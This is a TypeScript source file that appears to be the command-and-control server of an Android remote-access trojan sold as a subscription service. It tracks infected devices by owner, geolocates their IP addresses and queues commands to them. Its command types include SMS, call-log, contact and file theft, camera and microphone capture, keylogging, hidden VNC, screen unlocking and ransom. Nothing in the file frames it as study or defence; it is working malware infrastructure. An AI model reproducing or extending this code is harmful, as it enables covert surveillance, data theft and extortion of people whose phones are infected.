import crypto from 'node:crypto';
import geoip from 'geoip-lite';
import type { Server as HttpServer } from 'node:http';
import type { Socket } from 'socket.io';
import { Server as SocketIOServer } from 'socket.io';
import type { FastifyInstance } from 'fastify';
import { and, eq, lt, sql } from 'drizzle-orm';
import { getDb } from '../../db/client.js';
import { clients, commands } from '../../db/schema/index.js';
import { getConfig } from '../../config/index.js';
import { log, errMsg } from '../../shared/logger/index.js';
import { addLog } from '../../shared/audit/index.js';
import { safeEqualSecret, isSameOrigin } from '../../shared/utils/index.js';
import { resolveSessionFromToken, getUserDeviceSecret, getAllDeviceSecrets } from '../auth/index.js';
import {
  createCommand,
  markCommandDeliveredIfSent,
  markCommandResponded,
  markCommandSent,
  takeQueuedCommands,
  updateCommandStatus,
} from '../../modules/devices/command-repository.js';
import { getDeviceOwnerId as lookupDeviceOwner } from '../../modules/devices/client-repository.js';
import {
  isSubscriptionEnabled,
  evaluateUserAccess,
  onSubscriptionSettingsChange,
} from '../../modules/subscription/subscription-service.js';
import {
  parseEnvelope,
  orderEnvelope,
  SocketLink,
  Dispatcher,
  type Envelope,
  type Link,
  type HandlerContext,
} from './envelope/index.js';
import { StreamRegistry } from './transport/stream/stream-registry.js';
import { createPanelBridge, type PanelBridge } from './panel-bridge.js';
import { PanelHistory } from './panel-history.js';
import { transportMetrics } from './metrics.js';
import { registerAllHandlers } from './envelope/handlers/index.js';
import { forgetDeviceLocationTracker } from './envelope/handlers/location.handler.js';
import { sweepOrphanApks, sweepBuildWorkDirs } from '../storage/index.js';
import { getBuildUserIds } from '../../modules/builder/builder-repository.js';
import { env } from '../../config/index.js';

const TYPE_TO_DATA_TYPE: Record<string, string> = {
  device: 'info',
  permissions: 'permissions',
  sms: 'sms',
  calls: 'calls',
  contacts: 'contacts',
  apps: 'apps',
  visibility: 'fason',
  wifi: 'wifi',
  clipboard: 'clipboard',
  location: 'gps',
  camera: 'camera',
  mic: 'mic',
  files: 'files',
  notifications: 'notifications',
  keylogger: 'keylogger',
  hvnc: 'hvnc',
  unlock: 'unlock',
  ransome: 'ransome',
};

export interface DeviceContextInfo {
  connId: string;
  deviceId: string;
  ownerId: string | null;
  supportsHttpTransfer: boolean;
}

class SocketService {
  private io!: SocketIOServer;
  private settingsChangeListener: (() => void) | null = null;
  private sockets = new Map<string, Socket>();
  private links = new Map<string, Link>();
  private connCtx = new Map<string, HandlerContext>();
  private deviceOwners = new Map<string, string | null>();
  private deviceConnId = new Map<string, string>();
  private dispatcher = new Dispatcher();
  private streams = new StreamRegistry();
  private panel: PanelBridge | null = null;
  private history = new PanelHistory();
  private deviceCapabilities = new Map<string, Set<string>>();

  initialize(httpServer: HttpServer, _app: FastifyInstance): void {
    const config = getConfig();
    sweepOrphanApks(new Set(getBuildUserIds()));
    sweepBuildWorkDirs();

    this.settingsChangeListener = onSubscriptionSettingsChange(() => {
      try {
        this.io.emit('subscription:changed', { at: new Date().toISOString() });
      } catch (err) {
        log.warn(`Subscription change broadcast failed: ${errMsg(err)}`);
      }
    });

    const allowedOrigins = new Set(env.corsAllowedOrigins);

    this.io = new SocketIOServer(httpServer, {
      pingInterval: config.socket.pingInterval,
      pingTimeout: config.socket.pingTimeout,
      maxHttpBufferSize: config.socket.maxHttpBufferSize,
      cors: {
        origin: true,
        methods: config.socket.cors.methods,
      },
      allowRequest: (req, cb) => {
        const origin = req.headers.origin;
        if (!origin) return cb(null, true);
        if (allowedOrigins.has(origin)) return cb(null, true);
        if (isSameOrigin(origin, req.headers.host)) {
          allowedOrigins.add(origin);
          return cb(null, true);
        }
        return cb('Origin not allowed', false);
      },
      transports: config.socket.transports,
    });

    this.panel = createPanelBridge(this.io, this.history, (deviceId) => this.resolveOwner(deviceId));
    this.streams.setPanel(this.panel);

    transportMetrics.setActiveProvider(() => this.streams.activeSnapshot());
    registerAllHandlers(this.dispatcher);

    this.io.use(async (socket, next) => {
      try {
        if (socket.handshake.query.admin === 'true') {
          const token = (socket.handshake.auth?.token as string) || '';
          if (!token) return next(new Error('Authentication required'));
          const sessionUser = await resolveSessionFromToken(token);
          if (!sessionUser) return next(new Error('Invalid session'));
          if (sessionUser.role !== 'admin' && isSubscriptionEnabled()) {
            if (!sessionUser.permissions?.includes('payments:manage')) {
              const access = evaluateUserAccess(sessionUser.userId);
              if (!access.allowed) return next(new Error('Subscription required'));
            }
          }
          socket.panelUser = sessionUser;
          return next();
        }

        const id = String(socket.handshake.query.id || '');
        if (!id) return next(new Error('Device ID required'));
        if (!/^[A-Za-z0-9._-]{1,128}$/.test(id)) return next(new Error('Invalid device ID'));
        const token = String(socket.handshake.auth?.token || '');

        let matchedUserId: string | null = null;
        const existing = getDb().select({ ownerId: clients.ownerId }).from(clients).where(eq(clients.id, id)).get();
        if (existing?.ownerId) {
          const expected = getUserDeviceSecret(existing.ownerId);
          if (expected && safeEqualSecret(token, expected)) matchedUserId = existing.ownerId;
        } else {
          for (const { userId, deviceSecret } of getAllDeviceSecrets()) {
            if (safeEqualSecret(token, deviceSecret)) {
              matchedUserId = userId;
              break;
            }
          }
        }

        if (!matchedUserId) return next(new Error('Invalid device token'));
        socket.builderUserId = matchedUserId;
        next();
      } catch (err) {
        next(err instanceof Error ? err : new Error(String(err)));
      }
    });

    this.io.on('connection', (socket) => {
      if (socket.handshake.query.admin === 'true') this.handlePanelConnection(socket);
      else this.handleDeviceConnection(socket);
    });
  }

  private resolveOwner(deviceId: string): string | null {
    if (this.deviceOwners.has(deviceId)) return this.deviceOwners.get(deviceId) ?? null;
    const owner = lookupDeviceOwner(deviceId);
    this.deviceOwners.set(deviceId, owner);
    return owner;
  }

  private emitPanel(rooms: string[], event: string, payload: Record<string, unknown>, binary?: Buffer): void {
    if (!binary) {
      const seq = this.history.record(rooms, event, payload);
      if (seq > 0) {
        payload.seq = seq;
        transportMetrics.bump('panelRecordedEvents');
      }
    }
    for (const room of rooms) this.io.to(room).emit(event, payload, binary);
  }

  private panelRoomsFor(deviceId: string): string[] {
    const ownerId = this.resolveOwner(deviceId);
    return ownerId ? ['admin', `user:${ownerId}`] : ['admin'];
  }

  getRecentPanelEvents(deviceId: string, sinceSeq: number): { seq: number; event: string; payload: Record<string, unknown>; at: number }[] {
    return this.history.replaySince(sinceSeq, this.panelRoomsFor(deviceId)).events;
  }

  currentPanelSeq(): number {
    return this.history.currentSeq();
  }

  private handlePanelConnection(socket: Socket): void {
    const user = socket.panelUser;
    if (!user) {
      socket.disconnect(true);
      return;
    }
    const rooms: string[] = [`user:${user.userId}`];
    if (user.role === 'admin') rooms.unshift('admin');
    for (const room of rooms) socket.join(room);

    const rawSeq = (socket.handshake.auth as { lastSeq?: unknown } | undefined)?.lastSeq;
    const lastSeq = typeof rawSeq === 'number' && Number.isFinite(rawSeq) ? rawSeq : -1;
    const replay = this.history.replaySince(lastSeq, rooms);
    transportMetrics.bump('panelReplays');
    if (replay.resync) transportMetrics.bump('panelResyncs');
    socket.emit('panel:replay', { events: replay.events, resync: replay.resync, serverSeq: replay.serverSeq });
  }

  private handleDeviceConnection(socket: Socket): void {
    const connId = socket.id;
    const id = String(socket.handshake.query.id || '');
    const model = String(socket.handshake.query.model || '');
    const manf = String(socket.handshake.query.manf || '');
    const release = String(socket.handshake.query.release || '');
    const builderUserId = socket.builderUserId ?? null;

    const xff = socket.handshake.headers['x-forwarded-for'];
    const useXff = env.isProduction && !!xff;
    const rawIp = useXff ? (Array.isArray(xff) ? xff[0] : xff) : socket.handshake.address;
    const ip = (typeof rawIp === 'string' ? rawIp.split(',')[0] : String(rawIp)).trim();
    const geo = geoip.lookup(ip);

    const oldSocket = this.sockets.get(id);
    if (oldSocket && oldSocket !== socket) {
      const oldConnId = oldSocket.id;
      oldSocket.removeAllListeners('disconnect');
      oldSocket.disconnect(true);
      this.connCtx.delete(oldConnId);
      this.streams.abortAllForConnection(oldConnId);
    }

    const db = getDb();
    const existing = db.select().from(clients).where(eq(clients.id, id)).get();

    if (existing?.ownerId && builderUserId && existing.ownerId !== builderUserId) {
      log.warn(`Rejected device ${id}: owner mismatch`);
      socket.disconnect(true);
      return;
    }

    const now = new Date();
    const updates = {
      ip,
      country: geo?.country ?? null,
      city: geo?.city ?? null,
      timezone: geo?.timezone ?? null,
      lastSeen: now,
      online: true,
      reconnectCount: sql`${clients.reconnectCount} + 1`,
      deviceModel: model,
      deviceBrand: manf,
      deviceVersion: release,
    };

    if (existing) {
      const patch: Record<string, unknown> = { ...updates };
      if (builderUserId && !existing.ownerId) patch.ownerId = builderUserId;
      db.update(clients).set(patch).where(eq(clients.id, id)).run();
    } else {
      const { reconnectCount: _reconnectCount, ...plainUpdates } = updates;
      void _reconnectCount;
      db.insert(clients)
        .values({ id, ...plainUpdates, reconnectCount: 1, ownerId: builderUserId || null })
        .onConflictDoUpdate({
          target: clients.id,
          set: { ...updates, ...(builderUserId ? { ownerId: builderUserId } : {}) },
        })
        .run();
    }

    this.sockets.set(id, socket);
    this.deviceConnId.set(id, connId);
    const link = new SocketLink(socket);

    this.links.set(id, link);

    this.emitPanel(this.panelRoomsFor(id), 'client:connect', { id, model, ip });
    addLog(
      'CONNECTION',
      'CLIENT',
      `Device ${id} connected from ${ip}`,
      JSON.stringify({ ip, country: geo?.country, city: geo?.city, model, manf }),
    );

    this.drainQueuedCommands(id, link);

    const ctx: HandlerContext = {
      connId,
      deviceId: id,
      ownerId: this.resolveOwner(id),
      protoVersion: 2,
      streamRegistry: this.streams,
      replyCommand: (cmdId, summary) => this.replyCommand(id, cmdId, summary),
      replyError: (cmdId, errorMessage) => this.replyError(id, cmdId, errorMessage),
      broadcastPanel: (event, data, binary) => this.panel!.broadcast(id, event, data, binary),
      broadcastTyped: (type, action, data) => this.panel!.broadcast(id, 'client:data', { ...data, type, action }),
    };
    this.connCtx.set(connId, ctx);

    socket.on('order', (raw: string) => this.onOrder(connId, id, raw, link, ctx));
    socket.on('event', (raw: string, ackCb?: (r: unknown) => void) => this.onEvent(id, raw, link, ctx, ackCb));
    socket.on('binary', (frame: Buffer) => {
      try {
        this.streams.handleFrame(connId, id, frame, link);
      } catch (err) {
        log.warn(`Frame dropped: ${errMsg(err)}`);
      }
    });
    socket.on('disconnect', () => this.handleDisconnect(id, connId, socket));
    socket.on('error', (err: Error) => log.error(`Socket ${id}: ${err.message}`));
  }

  private drainQueuedCommands(deviceId: string, link: Link): void {
    const queued = takeQueuedCommands(deviceId);
    for (const entry of queued) {
      if (!link.isConnected()) return;
      let env: Envelope | null = null;
      try {
        env = entry.envelope ? parseEnvelope(entry.envelope) : null;
      } catch {
        env = null;
      }
      if (!env) {
        updateCommandStatus(entry.id, deviceId, 'failed', 'Queued envelope unreadable');
        continue;
      }

      if (!markCommandSent(entry.id, deviceId)) continue;
      transportMetrics.bump('commandsSent');
      link.emit('order', env, () => this.confirmDelivery(deviceId, entry.id));
      this.emitPanel(this.panelRoomsFor(deviceId), 'client:command', {
        id: deviceId,
        commandId: entry.id,
        status: 'sent',
        dataType: TYPE_TO_DATA_TYPE[env.type] ?? 'unknown',
      });
    }
  }

  private onEvent(deviceId: string, raw: string, link: Link, ctx: HandlerContext, ackCb?: (r: unknown) => void): void {
    let env: Envelope;
    try {
      env = parseEnvelope(raw);
    } catch (err) {
      log.warn(`Bad event from ${deviceId}: ${errMsg(err)}`);
      if (ackCb) ackCb({ ok: false });
      return;
    }

    if (env.type === 'ready') {
      const proto = Number(env.data?.proto ?? 1);
      ctx.protoVersion = proto;
      const capabilities = Array.isArray(env.data?.capabilities) ? (env.data!.capabilities as string[]) : [];
      this.deviceCapabilities.set(deviceId, new Set(capabilities));
      addLog('CONNECTION', 'CLIENT', `Device ${deviceId} ready (proto ${proto}, caps: ${capabilities.join(',')})`);

      this.restoreGpsStream(deviceId);
      if (ackCb) ackCb({ ok: true });
      return;
    }

    this.dispatcher.dispatchEvent(env, link, ctx, ackCb);
  }

  private onOrder(connId: string, deviceId: string, raw: string, link: Link, ctx: HandlerContext): void {
    let env: Envelope;
    try {
      env = parseEnvelope(raw);
    } catch (err) {
      log.warn(`Bad order from ${deviceId}: ${errMsg(err)}`);
      return;
    }
    this.dispatcher.dispatch(env, link, ctx);
  }

  private confirmDelivery(deviceId: string, commandId: string): void {
    if (!commandId) return;
    try {
      if (!markCommandDeliveredIfSent(commandId, deviceId)) return;
      transportMetrics.bump('commandsAcked');
      this.emitPanel(this.panelRoomsFor(deviceId), 'client:command', {
        id: deviceId,
        commandId,
        status: 'delivered',
        dataType: this.dataTypeForCommand(commandId),
      });
    } catch (err) {
      log.warn(`Delivery confirm failed: ${errMsg(err)}`);
    }
  }

  private dataTypeForCommand(commandId: string): string {
    try {
      const row = getDb().select({ type: commands.type }).from(commands).where(eq(commands.id, commandId)).get();
      return row ? (TYPE_TO_DATA_TYPE[row.type] ?? 'unknown') : 'unknown';
    } catch {
      return 'unknown';
    }
  }

  private replyCommand(deviceId: string, commandId: string, summary?: string): void {
    if (!commandId) return;
    try {
      markCommandResponded(commandId, deviceId, summary);
      transportMetrics.bump('commandsResponded');
      this.emitPanel(this.panelRoomsFor(deviceId), 'client:command', {
        id: deviceId,
        commandId,
        status: 'responded',
        summary,
      });
    } catch (err) {
      log.warn(`Reply failed: ${errMsg(err)}`);
    }
  }

  private replyError(deviceId: string, commandId: string, errorMessage: string): void {
    if (!commandId) return;
    try {
      updateCommandStatus(commandId, deviceId, 'failed', errorMessage);
      transportMetrics.bump('commandsFailed');
      this.emitPanel(this.panelRoomsFor(deviceId), 'client:command', {
        id: deviceId,
        commandId,
        status: 'error',
        summary: errorMessage,
      });
    } catch (err) {
      log.warn(`Error reply failed: ${errMsg(err)}`);
    }
  }

  private handleDisconnect(id: string, connId: string, socket: Socket): void {
    if (this.sockets.get(id) !== socket) return;

    getDb().update(clients).set({ online: false, lastSeen: new Date() }).where(eq(clients.id, id)).run();
    this.sockets.delete(id);
    this.links.delete(id);
    this.deviceOwners.delete(id);

    this.panel?.forget(id);
    this.deviceConnId.delete(id);
    this.deviceCapabilities.delete(id);

    forgetDeviceLocationTracker(id);
    this.connCtx.delete(connId);
    this.streams.abortAllForConnection(connId);

    addLog('DISCONNECTION', 'CLIENT', `Device ${id} disconnected`);
    this.emitPanel(this.panelRoomsFor(id), 'client:disconnect', { id });
  }

  sendEnvelope(
    clientId: string,
    type: string,
    action: string,
    data: Record<string, unknown> = {},
    providedCommandId?: string,
    loggedData?: Record<string, unknown>,
  ): { sent: boolean; queued: boolean; commandId: string } {
    const commandId = providedCommandId || crypto.randomUUID();
    const dataToLog = loggedData ?? data;
    const link = this.links.get(clientId);
    const envelope = orderEnvelope(commandId, type, action, data);

    if (link && link.isConnected()) {
      createCommand(commandId, clientId, type, action, JSON.stringify(dataToLog), 'sent');
      transportMetrics.bump('commandsSent');
      link.emit('order', envelope, () => this.confirmDelivery(clientId, commandId));
      this.emitPanel(this.panelRoomsFor(clientId), 'client:command', {
        id: clientId,
        commandId,
        status: 'sent',
        dataType: TYPE_TO_DATA_TYPE[type] ?? 'unknown',
      });
      addLog('COMMAND', 'SOCKET', `Sent ${type}/${action} to ${clientId}`, JSON.stringify({ commandId }));
      return { sent: true, queued: false, commandId };
    }

    createCommand(commandId, clientId, type, action, JSON.stringify(dataToLog), 'queued', JSON.stringify(envelope));
    addLog('COMMAND', 'QUEUE', `Queued ${type}/${action} for ${clientId}`, JSON.stringify({ commandId }));
    return { sent: false, queued: true, commandId };
  }

  broadcastToOwner(deviceId: string, ownerId: string | null, event: string, payload: Record<string, unknown>): void {
    const rooms = ownerId ? ['admin', `user:${ownerId}`] : ['admin'];
    this.emitPanel(rooms, event, payload);
  }

  private restoreGpsStream(clientId: string): void {
    const client = getDb()
      .select({ gpsInterval: clients.gpsInterval })
      .from(clients)
      .where(eq(clients.id, clientId))
      .get();
    if (client?.gpsInterval && client.gpsInterval > 0) {
      this.sendEnvelope(clientId, 'location', 'stream_start', { intervalMs: client.gpsInterval * 1000 });
    }
  }

  setGps(clientId: string, interval: number): void {
    getDb().update(clients).set({ gpsInterval: interval }).where(eq(clients.id, clientId)).run();
    if (interval > 0) this.sendEnvelope(clientId, 'location', 'stream_start', { intervalMs: interval * 1000 });
    else this.sendEnvelope(clientId, 'location', 'stream_stop', {});
  }

  getOnlineCount(): number {
    return this.sockets.size;
  }

  isClientConnected(clientId: string): boolean {
    return this.sockets.has(clientId);
  }

  getIO(): SocketIOServer {
    return this.io;
  }

  getTransportSnapshot(): ReturnType<typeof transportMetrics.snapshot> {
    return transportMetrics.snapshot();
  }

  get streamRegistry(): StreamRegistry {
    return this.streams;
  }

  getDeviceContext(deviceId: string): DeviceContextInfo | null {
    const connId = this.deviceConnId.get(deviceId);
    if (!connId) return null;
    const ctx = this.connCtx.get(connId);
    if (!ctx) return null;
    return {
      connId: ctx.connId,
      deviceId: ctx.deviceId,
      ownerId: ctx.ownerId,
      supportsHttpTransfer: true,
    };
  }

  getDeviceLink(deviceId: string): Link | null {
    return this.links.get(deviceId) ?? null;
  }

  invalidateDeviceOwner(deviceId: string): void {
    this.deviceOwners.delete(deviceId);
    this.panel?.forget(deviceId);
  }

  getDeviceOwnerIdCached(deviceId: string): string | null {
    if (this.deviceOwners.has(deviceId)) return this.deviceOwners.get(deviceId) ?? null;
    return this.resolveOwner(deviceId);
  }

  sweepPanelHistory(ttlMs: number = 30 * 60 * 1000): number {
    return this.history.sweepStaleRooms(ttlMs);
  }

  cleanupStaleTransfers(): void {
    this.streams.cleanupStale();
  }

  cleanupStaleClients(): number {
    const cutoff = new Date(Date.now() - 7 * 24 * 60 * 60 * 1000);
    const result = getDb()
      .delete(clients)
      .where(and(eq(clients.online, false), lt(clients.lastSeen, cutoff)))
      .run();
    return Number(result.changes);
  }

  markDisconnectedClients(): void {
    const db = getDb();
    const online = db.select({ id: clients.id }).from(clients).where(eq(clients.online, true)).all();
    const now = new Date();
    for (const client of online) {
      if (this.sockets.has(client.id)) continue;
      db.update(clients).set({ online: false, lastSeen: now }).where(eq(clients.id, client.id)).run();
      this.emitPanel(this.panelRoomsFor(client.id), 'client:disconnect', { id: client.id });
    }
  }

  disconnectClient(clientId: string): void {
    const socket = this.sockets.get(clientId);
    if (!socket) return;

    socket.removeAllListeners();
    socket.disconnect(true);
    this.handleDisconnect(clientId, socket.id, socket);
  }

  broadcast(event: string, data: Record<string, unknown>): void {
    this.emitPanel(['admin'], event, data);
  }

  sendToUser(userId: string, event: string, data: Record<string, unknown>): void {
    this.emitPanel([`user:${userId}`], event, data);
  }

  shutdown(): void {
    if (this.settingsChangeListener) {
      this.settingsChangeListener();
      this.settingsChangeListener = null;
    }
    this.sockets.clear();
    this.links.clear();
    this.deviceOwners.clear();
    this.deviceConnId.clear();
    this.deviceCapabilities.clear();
    this.connCtx.clear();

    this.io.close();
  }
}

export const socketService = new SocketService();
